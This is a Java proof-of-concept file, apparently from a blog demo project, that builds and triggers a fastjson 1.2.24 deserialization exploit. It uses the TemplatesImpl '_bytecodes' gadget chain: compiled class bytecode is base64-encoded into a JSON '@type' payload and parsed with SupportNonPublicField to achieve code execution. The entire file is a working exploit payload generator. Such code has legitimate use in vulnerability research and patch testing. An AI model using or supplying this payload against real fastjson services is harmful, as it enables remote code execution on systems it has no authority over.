package com.nk7.demo.templates;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.Feature;
import com.alibaba.fastjson.parser.ParserConfig;
import javassist.ClassPool;

import java.util.Base64;

/**
 * 博客「TemplatesImpl + _bytecodes」链；需 Feature.SupportNonPublicField。
 * 仅建议在 fastjson 1.2.24 附近版本配合 -Pfv-124 使用。
 * <p>
 * mvn -q exec:java -Dexec.mainClass=com.wuya.demo.templates.TemplatesPoc124 -Pfv-124
 */
public class TemplatesPoc124 {

    public static void main(String[] args) throws Exception {
        byte[] code = ClassPool.getDefault().get(RCETest.class.getName()).toBytecode();
        String payload = buildPayload(code);
        System.out.println(payload);
        ParserConfig parserConfig = new ParserConfig();
        JSON.parseObject(payload, Object.class, parserConfig, Feature.SupportNonPublicField);
    }

    static String buildPayload(byte[] code) {
        String b64 = Base64.getEncoder().encodeToString(code);
        return "{\n"
                + "  \"@type\":\"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl\",\n"
                + "  \"_bytecodes\":[\"" + b64 + "\"],\n"
                + "  \"_name\":\"HelloTemplatesImpl\",\n"
                + "  \"_tfactory\":{ \"@type\":\"com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl\" },\n"
                + "  \"_outputProperties\":{}\n"
                + "}";
    }
}
